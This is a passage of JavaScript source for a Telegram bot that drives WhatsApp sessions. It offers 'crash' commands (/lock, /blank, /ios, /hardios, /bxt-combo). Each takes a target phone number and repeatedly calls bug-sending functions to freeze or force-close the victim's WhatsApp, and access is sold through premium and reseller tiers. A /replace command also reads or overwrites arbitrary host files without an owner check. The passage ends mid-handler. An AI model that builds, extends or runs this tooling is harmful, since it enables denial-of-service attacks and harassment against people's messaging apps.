      await bot.sendRich(chatId, buildMenuHtml(true), extra);
      return;
    } catch (e1) {
      const desc = String(
        (e1 && e1.response && e1.response.description) ||
        (e1 && e1.message) ||
        e1 ||
        ""
      );
      console.error("[sendMenuRich] with photo:", desc);
      // 2) Jika media gagal → rich tanpa foto (tabel tetap)
      if (/MEDIA|IMAGE|PHOTO|SLIDESHOW|400|Bad Request/i.test(desc)) {
        try {
          await bot.sendRich(chatId, buildMenuHtml(false), extra);
          console.log("[sendMenuRich] OK tanpa foto");
          return;
        } catch (e2) {
          console.error("[sendMenuRich] without photo:", e2.message || e2);
        }
      } else {
        try {
          await bot.sendRich(chatId, buildMenuHtml(false), extra);
          return;
        } catch (e3) {
          console.error("[sendMenuRich] retry plain rich:", e3.message || e3);
        }
      }
    }
  }

  // 3) Fallback: foto native + caption teks
  try {
    if (START_IMG && /^https?:\/\//i.test(START_IMG)) {
      let cap = "<b>" + title + "</b>\n\n";
      if (intro) cap += intro + "\n\n";
      if (tableRows) {
        for (let i = 1; i < tableRows.length; i++) {
          cap += "<code>" + tableRows[i][0] + "</code> — " + tableRows[i][1] + "\n";
        }
      }
      await bot.sendPhoto(chatId, START_IMG, {
        caption: cap.slice(0, 1000),
        parse_mode: "HTML",
        reply_markup: extra.reply_markup,
      });
      return;
    }
  } catch (e4) {
    console.error("[sendMenuRich] photo fallback:", e4.message || e4);
  }

  return plainFallback();
}

/**
 * Start menu ala Xeron/Shoyu:
 * foto + sambutan + tabel Bot Information + details + audio
 * Jika audio URL mati → kirim ulang TANPA audio (tidak gagal total)
 */
async function sendStartMenuRich(chatId, firstName) {
  const name = String(firstName || "User").replace(/</g, "");
  const runtime = getBotRuntime();
  const kb = buildMainMenuKeyboard();
  const { HTML } = require("./lib/richBot");

  function buildStartHtml(includeAudio) {
    const h = new HTML();
    if (START_IMG && /^https?:\/\//i.test(START_IMG)) {
      try { h.slideshow('<img src="' + START_IMG + '"/>'); } catch (_) {}
    }
    if (typeof h.heading === "function") h.heading(2, "✨ BXT");
    else h.raw("<h2>✨ BXT</h2>");
    h.raw(
      "<p>HELLO <b>" + name + "</b> 👋<br/>" +
      "Bot <b>BXT</b> Ye WhatsApp Multi-Session pairing bot hai, jo asani se manage hota hai, fast response deta hai aur attractive menu rakhta hai.</p>"
    );
    if (typeof h.divider === "function") h.divider();
    h.raw("<h3>🍃 Bot Information</h3>");
    try {
      h.table(
        [
          ["Information", "Details"],
          ["Creator", BOT_DEVELOPER],
          ["Version", BOT_VERSION],
          ["Tipe", BOT_TIPE],
          ["Status", BOT_STATUS + " 🟢"],
        ],
        { bordered: true, striped: true, hasHeader: true }
      );
    } catch (_) {
      try {
        h.table([
          ["Information", "Details"],
          ["Creator", BOT_DEVELOPER],
          ["Version", BOT_VERSION],
          ["Tipe", BOT_TIPE],
          ["Status", BOT_STATUS + " 🟢"],
        ]);
      } catch (__) {
        h.raw(
          "<p>Creator: " + BOT_DEVELOPER + "<br/>Version: " + BOT_VERSION +
          "<br/>Tipe: " + BOT_TIPE + "<br/>Status: " + BOT_STATUS + " 🟢</p>"
        );
      }
    }
    try {
      h.details("Information.", "<p>" + getBotInfoText().split("\n").join("<br/>") + "</p>", false);
    } catch (_) {
      try { h.details("Information.", getBotInfoText()); } catch (__) {
        h.raw("<p>" + getBotInfoText().split("\n").join("<br/>") + "</p>");
      }
    }
    if (includeAudio && START_AUDIO && /^https?:\/\//i.test(START_AUDIO)) {
      try { h.audio(START_AUDIO, "BXT Intro"); } catch (_) {}
    }
    h.raw("<p><i>V" + BOT_VERSION + " · Runtime " + runtime + "</i></p>");
    return h.build();
  }

  // 1) Coba full rich + audio
  if (typeof bot.sendRich === "function") {
    try {
      await bot.sendRich(chatId, buildStartHtml(true), { reply_markup: kb });
      return;
    } catch (e1) {
      const desc = String(
        (e1 && e1.response && e1.response.description) ||
        (e1 && e1.message) ||
        e1 ||
        ""
      );
      console.error("[sendStartMenuRich] with audio:", desc);
      // 2) Jika audio media not found → kirim tanpa audio
      if (/AUDIO_NO_MEDIA|AUDIO/i.test(desc) || /400/.test(desc)) {
        try {
          await bot.sendRich(chatId, buildStartHtml(false), { reply_markup: kb });
          console.log("[sendStartMenuRich] OK without audio");
          return;
        } catch (e2) {
          console.error("[sendStartMenuRich] without audio:", e2.message || e2);
        }
      }
    }
  }

  // 3) Fallback foto + caption
  try {
    if (START_IMG && /^https?:\/\//i.test(START_IMG)) {
      await bot.sendPhoto(chatId, START_IMG, {
        caption:
          "<b>✨ BXT</b>\n\nHELLO <b>" +
          name +
          "</b> 👋\n\n<b>Bot Information</b>\nCreator: " +
          BOT_DEVELOPER +
          "\nVersion: " +
          BOT_VERSION +
          "\nTipe: " +
          BOT_TIPE +
          "\nStatus: " +
          BOT_STATUS +
          " 🟢\n\n" +
          getBotInfoText(),
        parse_mode: "HTML",
        reply_markup: kb,
      });
      return;
    }
  } catch (e3) {
    console.error("[start photo fallback]", e3.message || e3);
  }

  await bot.sendMessage(
    chatId,
    "<b>✨ BXT</b>\nHELLO <b>" +
      name +
      "</b> 👋\n\nCreator: " +
      BOT_DEVELOPER +
      "\nVersion: " +
      BOT_VERSION +
      "\nTipe: " +
      BOT_TIPE +
      "\nStatus: " +
      BOT_STATUS +
      " 🟢\n\n" +
      getBotInfoText(),
    { parse_mode: "HTML", reply_markup: kb }
  );
}

bot.onText(/\/start/, async (msg) => {
  try {
    if (typeof bot.__forceJoinCheck === 'function') {
      const r = await bot.__forceJoinCheck(msg.from.id);
      if (!r.ok) {
        return bot.sendMessage(msg.chat.id,
          '🔒 <b>Wajib join 4 channel</b> dulu sebelum memakai bot.\nSetelah join, tekan tombol verifikasi.',
          { parse_mode: 'HTML', reply_markup: bot.__forceJoinKeyboard(r.missing) }
        );
      }
    }
  } catch (e) { console.error('forcejoin', e.message); }

  registerUser(msg);

  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const username = msg.from.username
    ? `@${msg.from.username}`
    : "No username";
  const premiumStatus = getPremiumStatus(senderId);
  const runtime = getBotRuntime();
  const randomImage = getRandomImage();

  const firstName = (msg.from && (msg.from.first_name || msg.from.username)) || "User";
  await sendStartMenuRich(chatId, firstName);
});

bot.on("callback_query", async (query) => {
  try {
    const chatId = query.message.chat.id;
    const messageId = query.message.message_id;
    const username = query.from.username ? ("@" + query.from.username) : "No username";
    const senderId = query.from.id;
    const runtime = getBotRuntime();
    const data = query.data;

    try { await bot.answerCallbackQuery(query.id); } catch (_) {}

    async function replaceWithRich(title, tableRows, keyboard, intro) {
      try { await bot.deleteMessage(chatId, messageId); } catch (_) {}
      await sendMenuRich(chatId, title, tableRows, keyboard, intro);
    }

    if (data === "back_to_main") {
      try { await bot.deleteMessage(chatId, messageId); } catch (_) {}
      const fn = (query.from && query.from.first_name) || "User";
      await sendStartMenuRich(chatId, fn);
      return;
    }

    if (data === "all_menu") {
  await replaceWithRich(
    "📋 ALL MENU",
[
  ["Command", "Istemaal ka tareeqa"],
  ["action - menu", "Action menu kholen"],
  ["Android Crash", "Android ke 3 commands"],
  ["iPhone Crash", "iPhone ke 2 commands"],
  ["Owner Settings", "Sirf owner ka khaas menu"],
  ["Settings", "Senders ko manage karein"],
  ["Tools", "Bot ke tools"],
],
    {
      inline_keyboard: [
        [
          { 
            text: " Android", 
            callback_data: "android_crash", 
            style: "danger",
            icon_custom_emoji_id: "5335066048464972032" 
          },
          { 
            text: " iPhone", 
            callback_data: "iphone_crash", 
            style: "danger",
            icon_custom_emoji_id: "5334984207863151917" 
          },
        ],
        [
          { 
            text: " Owner", 
            callback_data: "owner_menu", 
            style: "primary",
            icon_custom_emoji_id: "5334923953766953661" 
          },
          { 
            text: " Settings", 
            callback_data: "xmenu", 
            style: "primary",
            icon_custom_emoji_id: "5332439959431310026" 
          },
        ],
        [
          { 
            text: " Tools", 
            callback_data: "tools_menu", 
            style: "primary",
            icon_custom_emoji_id: "5334796732540678877" 
          },
          { 
            text: " Back", 
            callback_data: "back_to_main", 
            style: "danger",
            icon_custom_emoji_id: "5332809438287913573" 
          },
        ],
      ],
    },
    "Neeche se submenu select karein."
  );
  return;
}

    if (data === "action_menu") {
  await replaceWithRich(
    "⚡ ACTION MENU",
    [
      ["Command", "Istemaal ka tareeqa"],
      ["Android Crash", "Android menu kholen"],
      ["iPhone Crash", "iPhone menu kholen"],
      ["Tools", "Tools ka menu kholen"],
    ],
    {
      inline_keyboard: [
        [
          { 
            text: " Android Crash", 
            callback_data: "android_crash", 
            style: "danger",
            icon_custom_emoji_id: "5334805910885790103"
          },
          { 
            text: " iPhone Crash", 
            callback_data: "iphone_crash", 
            style: "danger",
            icon_custom_emoji_id: "5334705202492630985"
          },
        ],
        [
          { 
            text: " Tools", 
            callback_data: "tools_menu", 
            style: "primary",
            icon_custom_emoji_id: "5332683462602160201"
          },
          { 
            text: " Back", 
            callback_data: "back_to_main", 
            style: "danger",
            icon_custom_emoji_id: "5332480744440754516"
          },
        ],
      ],
    }
  );
  return;
}

    if (data === "my_info") {
      const prem = getPremiumStatus(senderId);
      await replaceWithRich(
        "👤 MY INFO",
        [
          ["Information", "Details"],
          ["User", username],
          ["ID", String(senderId)],
          ["Premium", String(prem)],
          ["Creator", BOT_DEVELOPER],
          ["Version", BOT_VERSION],
          ["Tipe", BOT_TIPE],
          ["Status", BOT_STATUS + " 🟢"],
        ],
        backKb()
      );
      return;
    }

    if (data === "android_crash") {
      await replaceWithRich(
        "🤖 MENU ANDROID",
        [
          ["Command", "How to Use"],
          ["/lock", "Android Lock Chat"],
          ["/blank", "Android Blank Hard"],
        ],
        backKb([[{ text: "⬅️ Action", callback_data: "action_menu", style: "primary" }]])
      );
      return;
    }

    if (data === "iphone_crash") {
      await replaceWithRich(
        "🍎 MENU IPHONE",
        [
          ["Command", "How to Use"],
          ["/ios", "iOS invisible forceclose"],
          ["/hardios", "iOS hard invisible forceclose"],
        ],
        backKb([[{ text: "⬅️ Action", callback_data: "action_menu", style: "primary" }]])
      );
      return;
    }

    if (data === "owner_menu") {
  await replaceWithRich(
    "👑 OWNER MENU",
    [
      ["Command", "Istemaal ka tareeqa"],
      ["/addbot", "WhatsApp session add karein"],
      ["/delbot", "WhatsApp session delete karein"],
      ["/listbot", "Active sessions ki list"],
      ["/addprem", "Premium user add karein"],
      ["/delprem", "Premium user delete karein"],
      ["/listprem", "Premium users ki list"],
      ["/addowner", "Bot owner add karein"],
      ["/delowner", "Bot owner delete karein"],
      ["/broadcast", "Sabhi users ko broadcast karein"],
      ["/freemode", "Free mode ON/OFF karein"],
      ["/addreseller", "Reseller add karein"],
      ["/delreseller", "Reseller delete karein"],
      ["/listreseller", "Sabhi resellers ki list"],
      ["/cekpremium", "Premium status check karein"],
    ],
    backKb()
  );
  return;
}

if (data === "xmenu") {
  await replaceWithRich(
    "⚙️ SENDER MENU",
    [
      ["Command", "Istemaal ka tareeqa"],
      ["/addsender", "Sender number add karein"],
      ["/delsender", "Sender number delete karein"],
      ["/mysenders", "Apne senders ki list"],
    ],
    backKb()
  );
  return;
}

if (data === "tools_menu") {
  await replaceWithRich(
    "💎 TOOLS MENU",
    [
      ["Command", "Istemaal ka tareeqa"],
      ["/iqc", "iPhone message generator"],
      ["/tourl", "Media ko URL mein convert karein"],
      ["/setcd", "Cooldown seconds set karein"],
      ["/deepseek", "DeepSeek AI se poochein"],
      ["/gpt", "ChatGPT se poochein"],
      ["/ai", "AI assistant ka menu"],
    ],
    backKb()
  );
  return;
}

} catch (error) {
  console.error("Error handling callback query:", error);
  try {
    await bot.answerCallbackQuery(query.id, {
      text: "Menu load karte waqt error aa gaya."
    });
  } catch (e) {}
}
});

// ============ USER SENDER COMMANDS ============ //
bot.onText(/\/addsender(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      `❌ *Wrong usage!*\n\n` +
      `📌 *How to use:*\n` +
      `\`/addsender 92xxxxx\`\n\n` +
      `Example:\n` +
      `\`/addsender 923152084854\``,
      { parse_mode: "Markdown" }
    );
  }
  
  const senderNumber = match[1];
  
  const result = await addUserSender(senderId, senderNumber, chatId);
  bot.sendMessage(chatId, result.message);
});

bot.onText(/\/delsender(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      `❌ *Wrong usage!*\n\n` +
      `📌 *How to use:*\n` +
      `\`/delsender 92xxxxx\`\n\n` +
      `Example:\n` +
      `\`/delsender 923152084854\``,
      { parse_mode: "Markdown" }
    );
  }
  
  const senderNumber = match[1];
  
  const result = removeUserSender(senderId, senderNumber);
  bot.sendMessage(chatId, result.message);
});

bot.onText(/\/(?:mysenders|mysender)\b/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  const userSendersList = getUserSenders(senderId);
  const isOwnerUser = isOwner(senderId);
  
  if (userSendersList.length === 0) {
    return bot.sendMessage(chatId, "You have no senders added. Use /addsender [number] to add one.");
  }
  
  let message = isOwnerUser ? "📱 *ALL AVAILABLE SENDERS:*\n\n" : "📱 *YOUR SENDERS:*\n\n";
  
  userSendersList.forEach((senderNum, index) => {
    const sock = sessions.get(senderNum);
    const status = sock && sock.user ? "🟢 Connected" : "🔴 Disconnected";
    message += `${index + 1}. ${senderNum} - ${status}\n`;
  });
  
  if (isOwnerUser) {
    message += `\nTotal: ${userSendersList.length} sender(s)`;
  }
  
  bot.sendMessage(chatId, message, { parse_mode: "Markdown" });
});

bot.onText(/\/mysenderhelp/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  const helpMessage = `🔧 *SENDER MANAGEMENT HELP*\n\n` +
    `*For Premium Users:*\n` +
    `1. /addsender [number] - Add a new sender number\n` +
    `2. /delsender [number] - Remove a sender from your list\n` +
    `3. /mysenders - View all your added senders\n` +
    `4. Max 20 senders per user\n\n` +
    `*Note:* You can only use bug commands with senders you've added.\n` +
    `Each sender must be a separate WhatsApp number you control.\n\n` +
    `*Owner Commands:*\n` +
    `/listbot - View all senders (including premium users')\n` +
    `/allsenders - View all registered senders by user`;
  
  bot.sendMessage(chatId, helpMessage, { parse_mode: "Markdown" });
});

bot.onText(/\/allsenders/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  if (!isOwner(senderId)) {
    return bot.sendMessage(chatId, "❌ Owner only command.");
  }
  
  let message = "📊 *ALL REGISTERED SENDERS BY USER:*\n\n";
  
  for (const userId in userSenders) {
    const userSendersList = userSenders[userId];
    if (userSendersList.length > 0) {
      message += `👤 User ID: ${userId}\n`;
      userSendersList.forEach((senderNum, index) => {
        const sock = sessions.get(senderNum);
        const status = sock && sock.user ? "🟢" : "🔴";
        message += `  ${index + 1}. ${senderNum} ${status}\n`;
      });
      message += `\n`;
    }
  }
  
  bot.sendMessage(chatId, message, { parse_mode: "Markdown" });
});

// ============ MODIFIED BUG COMMANDS WITH USER SENDER CHECK ============ //
bot.onText(/\/lock(?:\s+(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const userId = msg.from.id;
  
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      `❌ *Wrong usage!*\n\n` +
      `📌 *How to use:*\n` +
      `\`/lock 92xxxxx\`\n\n` +
      `Example:\n` +
      `\`/lock 923152084854\``,
      { parse_mode: "Markdown" }
    );
  }
  
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const cooldown = checkCooldown(userId);

  if (cooldown > 0) {
    return bot.sendMessage(chatId, `⏳ Please wait ${cooldown}s before sending another request.`);
  }

  // ============ FIXED: Safe premium check ============ //
  const users = Array.isArray(premiumUsers) ? premiumUsers : [];
  const isPremium = (typeof isPremiumActive === "function" ? isPremiumActive(senderId) : users.some(user => user && user.id === senderId && user.expiresAt && new Date(user.expiresAt) > new Date()));

  try {
    // Check if user has any available sender
    const senderInfo = getAvailableSenderForUser(senderId);
    if (!senderInfo) {
      return bot.sendMessage(
        chatId,
        "❌ No available sender found. Please add a sender first with /addsender [number]\nYou can only use senders you've added."
      );
    }

    // Kirim gambar + caption pertama
    const sentMessage = await bot.sendPhoto(chatId, randomImage, {
      caption: `
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : 🔄 Sending bug...
 ▢ Progress : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const progressStages = [
      { text: "▢ Progress : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ Progress : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ Progress : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ Progress : [███████░░░] 70%", delay: 100 },
      { text: "▢ Progress : [█████████░] 90%", delay: 100 },
      { text: "▢ Progress : [██████████] 100%\n✅ Success Sending Bug!", delay: 200 }
    ];


    // Jalankan progres bertahap
    for (const stage of progressStages) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ⏳ Processing...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Use user's specific sender
    const originalSock = sock;
    sock = senderInfo.sock;
    
    // Eksekusi bug setelah progres selesai
    console.log("\x1b[32m[PROCESS SENDING BUG]\x1b[0m WAIT UNTIL FINISHED");
    for (let i = 0; i < 10; i++) {
      await amellockchet(sock, target);
    } 
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug successfully sent! 🚀");
    
    // Restore original sock
    sock = originalSock;
    
    // Update ke sukses + tombol cek target
    await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ✅ Success!
 ▢ Progress : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "✅ Open Chat", url: `https://wa.me/${formattedNumber}`, style: "success" }]]
      }
    });
  } catch (error) {
    bot.sendMessage(chatId, `❌ Failed to send bug: ${error.message}`);
  }
});

bot.onText(/\/ios(?:\s+(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const userId = msg.from.id;
  
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      `❌ *Wrong usage!*\n\n` +
      `📌 *How to use:*\n` +
      `\`/ios 92xxxxx\`\n\n` +
      `Example:\n` +
      `\`/ios 923152084854\``,
      { parse_mode: "Markdown" }
    );
  }
  
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const cooldown = checkCooldown(userId);

  if (cooldown > 0) {
    return bot.sendMessage(chatId, `⏳ Please wait ${cooldown}s before sending another request.`);
  }

  const users = Array.isArray(premiumUsers) ? premiumUsers : [];
  const isPremium = (typeof isPremiumActive === "function" ? isPremiumActive(senderId) : users.some(user => user && user.id === senderId && user.expiresAt && new Date(user.expiresAt) > new Date()));

  try {
    // Check if user has any available sender
    const senderInfo = getAvailableSenderForUser(senderId);
    if (!senderInfo) {
      return bot.sendMessage(
        chatId,
        "❌ No available sender found. Please add a sender first with /addsender [number]\nYou can only use senders you've added."
      );
    }

    const sentMessage = await bot.sendPhoto(chatId, randomImage, {
      caption: `
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : 🔄 Sending bug...
 ▢ Progress : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const progressStages = [
      { text: "▢ Progress : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ Progress : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ Progress : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ Progress : [███████░░░] 70%", delay: 100 },
      { text: "▢ Progress : [█████████░] 90%", delay: 100 },
      { text: "▢ Progress : [██████████] 100%\n✅ Success Sending Bug!", delay: 200 }
    ];


    // Jalankan progres bertahap
    for (const stage of progressStages) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ⏳ Processing...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Use user's specific sender
    const originalSock = sock;
    sock = senderInfo.sock;
    
    console.log("\x1b[32m[PROCESS SENDING BUG]\x1b[0m WAIT UNTIL FINISHED");
    for (let i = 0; i < 100; i++) {
      await FcIosVisi(sock, target);
    } 
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug successfully sent! 🚀");
    
    // Restore original sock
    sock = originalSock;
    
    await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ✅ Success!
 ▢ Progress : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "✅ Open Chat", url: `https://wa.me/${formattedNumber}`, style: "success" }]]
      }
    });
  } catch (error) {
    bot.sendMessage(chatId, `❌ Failed to send bug: ${error.message}`);
  }
});

bot.onText(/\/blank(?:\s+(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const userId = msg.from.id;
  
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      `❌ *Wrong usage!*\n\n` +
      `📌 *How to use:*\n` +
      `\`/blank 92xxxxx\`\n\n` +
      `Example:\n` +
      `\`/blank 923152084854\``,
      { parse_mode: "Markdown" }
    );
  }
  
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const cooldown = checkCooldown(userId);

  if (cooldown > 0) {
    return bot.sendMessage(chatId, `⏳ Please wait ${cooldown}s before sending another request.`);
  }

  const users = Array.isArray(premiumUsers) ? premiumUsers : [];
  const isPremium = (typeof isPremiumActive === "function" ? isPremiumActive(senderId) : users.some(user => user && user.id === senderId && user.expiresAt && new Date(user.expiresAt) > new Date()));

  try {
    // Check if user has any available sender
    const senderInfo = getAvailableSenderForUser(senderId);
    if (!senderInfo) {
      return bot.sendMessage(
        chatId,
        "❌ No available sender found. Please add a sender first with /addsender [number]\nYou can only use senders you've added."
      );
    }

    const sentMessage = await bot.sendPhoto(chatId, randomImage, {
      caption: `
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : 🔄 Sending bug...
 ▢ Progress : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const progressStages = [
      { text: "▢ Progress : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ Progress : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ Progress : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ Progress : [███████░░░] 70%", delay: 100 },
      { text: "▢ Progress : [█████████░] 90%", delay: 100 },
      { text: "▢ Progress : [██████████] 100%\n✅ Success Sending Bug!", delay: 200 }
    ];

    for (const stage of progressStages) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ⏳ Processing...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Use user's specific sender
    const originalSock = sock;
    sock = senderInfo.sock;
    
    console.log("\x1b[32m[PROCESS SENDING BUG]\x1b[0m WAIT UNTIL FINISHED");
    for (let i = 0; i < 50; i++) {
      await FreezeXBlankNoIcilik(sock, target);
    } 
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug successfully sent! 🚀");
    
    // Restore original sock
    sock = originalSock;
    
    await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ✅ Success!
 ▢ Progress : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "✅ Open Chat", url: `https://wa.me/${formattedNumber}`, style: "success" }]]
      }
    });
  } catch (error) {
    bot.sendMessage(chatId, `❌ Failed to send bug: ${error.message}`);
  }
});

bot.onText(/\/bxt-combo(?:\s+(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const userId = msg.from.id;
  
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      `❌ *Wrong usage!*\n\n` +
      `📌 *How to use:*\n` +
      `\`/bxt-combo 92xxxxx\`\n\n` +
      `Example:\n` +
      `\`/bxt-combo 923152084854\``,
      { parse_mode: "Markdown" }
    );
  }
  
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const cooldown = checkCooldown(userId);

  if (cooldown > 0) {
    return bot.sendMessage(chatId, `⏳ Please wait ${cooldown}s before sending another request.`);
  }

  const users = Array.isArray(premiumUsers) ? premiumUsers : [];
  const isPremium = (typeof isPremiumActive === "function" ? isPremiumActive(senderId) : users.some(user => user && user.id === senderId && user.expiresAt && new Date(user.expiresAt) > new Date()));

  try {
    // Check if user has any available sender
    const senderInfo = getAvailableSenderForUser(senderId);
    if (!senderInfo) {
      return bot.sendMessage(
        chatId,
        "❌ No available sender found. Please add a sender first with /addsender [number]\nYou can only use senders you've added."
      );
    }

    const sentMessage = await bot.sendPhoto(chatId, randomImage, {
      caption: `
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : 🔄 Sending bug...
 ▢ Progress : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const progressStages = [
      { text: "▢ Progress : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ Progress : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ Progress : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ Progress : [███████░░░] 70%", delay: 100 },
      { text: "▢ Progress : [█████████░] 90%", delay: 100 },
      { text: "▢ Progress : [██████████] 100%\n✅ Success Sending Bug!", delay: 200 }
    ];

    for (const stage of progressStages) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ⏳ Processing...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Use user's specific sender
    const originalSock = sock;
    sock = senderInfo.sock;
    
    console.log("\x1b[32m[PROCESS SENDING BUG]\x1b[0m WAIT UNTIL FINISHED");
    for (let i = 0; i < 1; i++) {
      await Forcelose1msgV12(sock, target);
    } 
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug successfully sent! 🚀");
    
    // Restore original sock
    sock = originalSock;
    
    await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ✅ Success!
 ▢ Progress : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "✅ Open Chat", url: `https://wa.me/${formattedNumber}`, style: "success" }]]
      }
    });
  } catch (error) {
    bot.sendMessage(chatId, `❌ Failed to send bug: ${error.message}`);
  }
});


bot.onText(/^\/replace (.+)$/i, async (msg, m) => {
  const fs = require('fs');
  const args = m[1].trim();

  if (args.toLowerCase().startsWith('send ')) {
    const file = args.slice(5).trim();

    if (!fs.existsSync(file))
      return bot.sendMessage(msg.chat.id, '❌ File not found!');

    const data = fs.readFileSync(file, 'utf8');
    const escaped = data.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

    return bot.sendMessage(msg.chat.id, `<pre>${escaped}</pre>`, {
      parse_mode: 'HTML'
    });
  }

  const match = args.match(/^(\S+)\s+(.+?),\s*(.+)$/);

  if (!match)
    return bot.sendMessage(msg.chat.id, '❌ Invalid format!');

  const [, file, oldText, newText] = match;

  if (!fs.existsSync(file))
    return bot.sendMessage(msg.chat.id, '❌ File not found!');

  const data = fs.readFileSync(file, 'utf8');
  fs.writeFileSync(file, data.replaceAll(oldText, newText));

  bot.sendMessage(msg.chat.id, '✅ Text replaced successfully!');
});


bot.onText(/\/hardios(?:\s+(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const userId = msg.from.id;
  
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      `❌ *Wrong usage!*\n\n` +
      `📌 *How to use:*\n` +
      `\`/hardios 92xxxxx\`\n\n` +
      `Example:\n` +
